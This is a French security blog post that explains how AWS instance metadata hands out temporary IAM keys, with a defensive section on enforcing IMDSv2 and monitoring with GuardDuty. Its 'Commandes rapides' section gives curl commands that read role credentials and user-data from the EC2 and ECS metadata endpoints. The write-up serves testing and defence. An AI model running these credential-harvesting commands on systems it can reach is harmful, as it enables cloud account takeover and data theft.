---
lang: fr
title: "AWS : métadonnées et clés temporaires"
permalink: /posts/aws-metadata-and-temporary-keys/
date: 2026-12-27 15:00:00 +0100
categories: [Cloud Security, AWS]
tags: [aws, cloud, imds, ssrf]
description: "Pourquoi une adresse à l'intérieur d'une machine distribue des clés, ce que la version 2 bloque vraiment, et où regardent les conteneurs."
---

## Quand l'utiliser

Quand vous avez un shell sur une machine EC2 ou dans un conteneur, ou une [SSRF](/posts/ssrf-and-xxe-making-the-server-ask/) dans une application hébergée sur AWS.

## Commandes rapides

Depuis la machine, avec la version 2 du service :

```bash
TOKEN=$(curl -s -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 300')
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/user-data
```

Si la version 1 est encore acceptée, une requête simple suffit :

```bash
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

Dans un conteneur ECS, l'adresse est différente :

```bash
env | grep AWS_
curl -s "http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI"
```

## Comment ça marche

Une application qui tourne sur AWS a besoin de clés pour lire un fichier ou une base. Plutôt que de les stocker sur le disque, AWS donne un **rôle** à la machine, et le service de métadonnées fournit des clés temporaires. Il ne répond que depuis la machine elle-même, sans demander qui appelle.

### Version 1 et version 2

| | Version 1 | Version 2 |
|---|---|---|
| Requête | un `GET` | un `PUT` pour obtenir un jeton, puis un `GET` avec un en-tête |
| SSRF habituelle | réussit | échoue : la méthode et l'en-tête sont imposés |
| Shell sur la machine | réussit | réussit |

La version 2 bloque la plupart des SSRF. Elle ne protège **pas** contre quelqu'un qui peut déjà lancer des commandes.

Une SSRF qui laisse choisir la méthode et les en-têtes, par exemple un proxy qui recopie toute la requête, passe quand même.

### La limite de sauts

La réponse au `PUT` ne peut traverser qu'un certain nombre de sauts réseau. Avec `1`, un conteneur sur un réseau séparé ne la reçoit pas. Avec `2`, si. La valeur dépend de la façon dont la machine a été lancée : vérifiez-la au lieu de la supposer.

### Trois endroits, trois identités

| Où je suis | Adresse | Identité |
|---|---|---|
| machine EC2 | `169.254.169.254` | le rôle de la machine |
| conteneur ECS | `169.254.170.2` et la variable | le rôle de la tâche |
| fonction Lambda | variables d'environnement | le rôle de la fonction |

Dans ECS sur EC2, les deux peuvent répondre. Le rôle de la machine est souvent plus large que celui de la tâche.

La suite est dans [d'une clé à ce qu'elle permet](/posts/aws-from-a-key-to-its-permissions/).

## Erreurs fréquentes

- **Une réponse vide.** La machine n'a peut-être aucun rôle. Ce n'est pas un échec de la technique.
- **Oublier `Token` en chargeant les clés.** Il faut les trois valeurs.
- **Utiliser les clés depuis votre ordinateur sans y penser.** AWS détecte les clés d'une machine utilisées ailleurs (GuardDuty). Prévenez le client, ou travaillez depuis la machine.
- **Négliger `user-data`.** Le script de démarrage contient souvent un mot de passe.

## Détection et atténuation

Listez les machines qui acceptent encore la version 1 (`optional`) :

```bash
aws ec2 describe-instances --region eu-west-3 --output table \
  --query 'Reservations[].Instances[].[InstanceId,MetadataOptions.HttpTokens,MetadataOptions.HttpPutResponseHopLimit]'
```

Exigez ensuite la version 2. Vérifiez d'abord dans CloudWatch, avec la métrique `MetadataNoToken`, qu'aucune application n'utilise encore la version 1 :

```bash
aws ec2 modify-instance-metadata-options --region eu-west-3 --instance-id <ID> \
  --http-tokens required --http-put-response-hop-limit 1
```

- Donner à chaque machine le plus petit rôle possible : c'est ce qui limite les dégâts quand le reste échoue.
- Poser l'exigence au niveau du compte, pour que les nouvelles machines en héritent.
- Activer GuardDuty et suivre les alertes `InstanceCredentialExfiltration`.
- Ne jamais mettre un secret dans `user-data`.

## Références

- [AWS : service de métadonnées d'instance](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html)
- [AWS : rôles IAM des tâches ECS](https://docs.aws.amazon.com/AmazonECS/latest/developerguide/task-iam-roles.html)
- [MITRE ATT&CK T1552.005 : Cloud Instance Metadata API](https://attack.mitre.org/techniques/T1552/005/)
